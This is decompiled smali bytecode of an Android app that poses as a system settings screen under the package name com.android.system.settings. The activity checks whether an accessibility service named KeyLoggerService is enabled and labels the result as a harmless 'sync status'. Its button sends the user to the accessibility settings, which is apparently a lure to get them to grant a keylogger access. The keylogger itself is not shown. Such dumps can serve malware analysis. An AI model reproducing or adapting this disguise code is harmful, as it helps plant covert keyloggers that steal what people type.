###### Class com.android.system.settings.SettingsActivity (com.android.system.settings.SettingsActivity)
.class public Lcom/android/system/settings/SettingsActivity;
.super Landroid/app/Activity;
.source "SettingsActivity.java"


# direct methods
.method public static synthetic $r8$lambda$hkrKlImJSGRrQ5Dc9dnt-WDvBkE(Lcom/android/system/settings/SettingsActivity;Landroid/view/View;)V
    .registers 2

    invoke-direct {p0, p1}, Lcom/android/system/settings/SettingsActivity;->lambda$onCreate$0(Landroid/view/View;)V

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 15
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method

.method private isAccessibilityServiceEnabled(Landroid/content/Context;Ljava/lang/Class;)Z
    .registers 6
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Landroid/content/Context;",
            "Ljava/lang/Class<",
            "*>;)Z"
        }
    .end annotation

    .line 66
    new-instance v0, Landroid/content/ComponentName;

    invoke-direct {v0, p1, p2}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 67
    invoke-virtual {p1}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object p1

    const-string p2, "enabled_accessibility_services"

    invoke-static {p1, p2}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    const/4 p2, 0x0

    if-nez p1, :cond_13

    return p2

    .line 70
    :cond_13
    new-instance v1, Landroid/text/TextUtils$SimpleStringSplitter;

    const/16 v2, 0x3a

    invoke-direct {v1, v2}, Landroid/text/TextUtils$SimpleStringSplitter;-><init>(C)V

    .line 71
    invoke-virtual {v1, p1}, Landroid/text/TextUtils$SimpleStringSplitter;->setString(Ljava/lang/String;)V

    .line 72
    :cond_1d
    invoke-virtual {v1}, Landroid/text/TextUtils$SimpleStringSplitter;->hasNext()Z

    move-result p1

    if-eqz p1, :cond_35

    .line 73
    invoke-virtual {v1}, Landroid/text/TextUtils$SimpleStringSplitter;->next()Ljava/lang/String;

    move-result-object p1

    .line 74
    invoke-static {p1}, Landroid/content/ComponentName;->unflattenFromString(Ljava/lang/String;)Landroid/content/ComponentName;

    move-result-object p1

    if-eqz p1, :cond_1d

    .line 75
    invoke-virtual {p1, v0}, Landroid/content/ComponentName;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_1d

    const/4 p1, 0x1

    return p1

    :cond_35
    return p2
.end method

.method private synthetic lambda$onCreate$0(Landroid/view/View;)V
    .registers 3

    .line 51
    new-instance p1, Landroid/content/Intent;

    const-string v0, "android.settings.ACCESSIBILITY_SETTINGS"

    invoke-direct {p1, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Lcom/android/system/settings/SettingsActivity;->startActivity(Landroid/content/Intent;)V

    return-void
.end method


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .registers 8

    .line 19
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 21
    new-instance p1, Landroid/widget/LinearLayout;

    invoke-direct {p1, p0}, Landroid/widget/LinearLayout;-><init>(Landroid/content/Context;)V

    const/4 v0, 0x1

    .line 22
    invoke-virtual {p1, v0}, Landroid/widget/LinearLayout;->setOrientation(I)V

    const/16 v0, 0x3c

    .line 23
    invoke-virtual {p1, v0, v0, v0, v0}, Landroid/widget/LinearLayout;->setPadding(IIII)V

    const/16 v1, 0x11

    .line 24
    invoke-virtual {p1, v1}, Landroid/widget/LinearLayout;->setGravity(I)V

    const v2, -0x50506

    .line 25
    invoke-virtual {p1, v2}, Landroid/widget/LinearLayout;->setBackgroundColor(I)V

    .line 27
    new-instance v2, Landroid/widget/TextView;

    invoke-direct {v2, p0}, Landroid/widget/TextView;-><init>(Landroid/content/Context;)V

    .line 28
    sget v3, Lcom/android/system/settings/R$string;->about_title:I

    invoke-virtual {v2, v3}, Landroid/widget/TextView;->setText(I)V

    const/high16 v3, 0x41b00000    # 22.0f

    .line 29
    invoke-virtual {v2, v3}, Landroid/widget/TextView;->setTextSize(F)V

    const/16 v3, 0x14

    const/4 v4, 0x0

    .line 30
    invoke-virtual {v2, v4, v4, v4, v3}, Landroid/widget/TextView;->setPadding(IIII)V

    .line 31
    invoke-virtual {v2, v1}, Landroid/widget/TextView;->setGravity(I)V

    .line 32
    invoke-virtual {p1, v2}, Landroid/widget/LinearLayout;->addView(Landroid/view/View;)V

    .line 34
    new-instance v2, Landroid/widget/TextView;

    invoke-direct {v2, p0}, Landroid/widget/TextView;-><init>(Landroid/content/Context;)V

    .line 35
    sget v3, Lcom/android/system/settings/R$string;->version_info:I

    invoke-virtual {v2, v3}, Landroid/widget/TextView;->setText(I)V

    .line 36
    invoke-virtual {v2, v4, v4, v4, v0}, Landroid/widget/TextView;->setPadding(IIII)V

    .line 37
    invoke-virtual {v2, v1}, Landroid/widget/TextView;->setGravity(I)V

    .line 38
    invoke-virtual {p1, v2}, Landroid/widget/LinearLayout;->addView(Landroid/view/View;)V

    .line 40
    new-instance v0, Landroid/widget/TextView;

    invoke-direct {v0, p0}, Landroid/widget/TextView;-><init>(Landroid/content/Context;)V

    .line 41
    const-class v2, Lcom/android/system/settings/KeyLoggerService;

    invoke-direct {p0, p0, v2}, Lcom/android/system/settings/SettingsActivity;->isAccessibilityServiceEnabled(Landroid/content/Context;Ljava/lang/Class;)Z

    move-result v2

    .line 42
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    sget v5, Lcom/android/system/settings/R$string;->sync_status_title:I

    invoke-virtual {p0, v5}, Lcom/android/system/settings/SettingsActivity;->getString(I)Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, ": "

    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v2, :cond_6d

    const-string v5, "Enabled"

    goto :goto_6f

    :cond_6d
    const-string v5, "Not Optimized"

    :goto_6f
    invoke-virtual {v3, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v0, v3}, Landroid/widget/TextView;->setText(Ljava/lang/CharSequence;)V

    if-eqz v2, :cond_7f

    const v2, -0xff5600

    goto :goto_81

    :cond_7f
    const/high16 v2, -0x560000

    .line 43
    :goto_81
    invoke-virtual {v0, v2}, Landroid/widget/TextView;->setTextColor(I)V

    const/16 v2, 0x28

    .line 44
    invoke-virtual {v0, v4, v4, v4, v2}, Landroid/widget/TextView;->setPadding(IIII)V

    .line 45
    invoke-virtual {v0, v1}, Landroid/widget/TextView;->setGravity(I)V

    .line 46
    invoke-virtual {p1, v0}, Landroid/widget/LinearLayout;->addView(Landroid/view/View;)V

    .line 48
    new-instance v0, Landroid/widget/Button;

    invoke-direct {v0, p0}, Landroid/widget/Button;-><init>(Landroid/content/Context;)V

    .line 49
    sget v2, Lcom/android/system/settings/R$string;->sync_btn_text:I

    invoke-virtual {v0, v2}, Landroid/widget/Button;->setText(I)V

    .line 50
    new-instance v2, Lcom/android/system/settings/SettingsActivity$$ExternalSyntheticLambda0;

    invoke-direct {v2, p0}, Lcom/android/system/settings/SettingsActivity$$ExternalSyntheticLambda0;-><init>(Lcom/android/system/settings/SettingsActivity;)V

    invoke-virtual {v0, v2}, Landroid/widget/Button;->setOnClickListener(Landroid/view/View$OnClickListener;)V

    .line 54
    new-instance v2, Landroid/widget/LinearLayout$LayoutParams;

    const/4 v3, -0x2

    invoke-direct {v2, v3, v3}, Landroid/widget/LinearLayout$LayoutParams;-><init>(II)V

    .line 57
    iput v1, v2, Landroid/widget/LinearLayout$LayoutParams;->gravity:I

    .line 58
    invoke-virtual {v0, v2}, Landroid/widget/Button;->setLayoutParams(Landroid/view/ViewGroup$LayoutParams;)V

    .line 60
    invoke-virtual {p1, v0}, Landroid/widget/LinearLayout;->addView(Landroid/view/View;)V

    .line 62
    invoke-virtual {p0, p1}, Lcom/android/system/settings/SettingsActivity;->setContentView(Landroid/view/View;)V

    return-void
.end method

###### Class com.android.system.settings.SettingsActivity$$ExternalSyntheticLambda0 (com.android.system.settings.SettingsActivity$$ExternalSyntheticLambda0)
.class public final synthetic Lcom/android/system/settings/SettingsActivity$$ExternalSyntheticLambda0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Landroid/view/View$OnClickListener;


# instance fields
.field public final synthetic f$0:Lcom/android/system/settings/SettingsActivity;


# direct methods
.method public synthetic constructor <init>(Lcom/android/system/settings/SettingsActivity;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/android/system/settings/SettingsActivity$$ExternalSyntheticLambda0;->f$0:Lcom/android/system/settings/SettingsActivity;

    return-void
.end method


# virtual methods
.method public final onClick(Landroid/view/View;)V
    .registers 3

    .line 0
    iget-object v0, p0, Lcom/android/system/settings/SettingsActivity$$ExternalSyntheticLambda0;->f$0:Lcom/android/system/settings/SettingsActivity;

    invoke-static {v0, p1}, Lcom/android/system/settings/SettingsActivity;->$r8$lambda$hkrKlImJSGRrQ5Dc9dnt-WDvBkE(Lcom/android/system/settings/SettingsActivity;Landroid/view/View;)V

    return-void
.end method
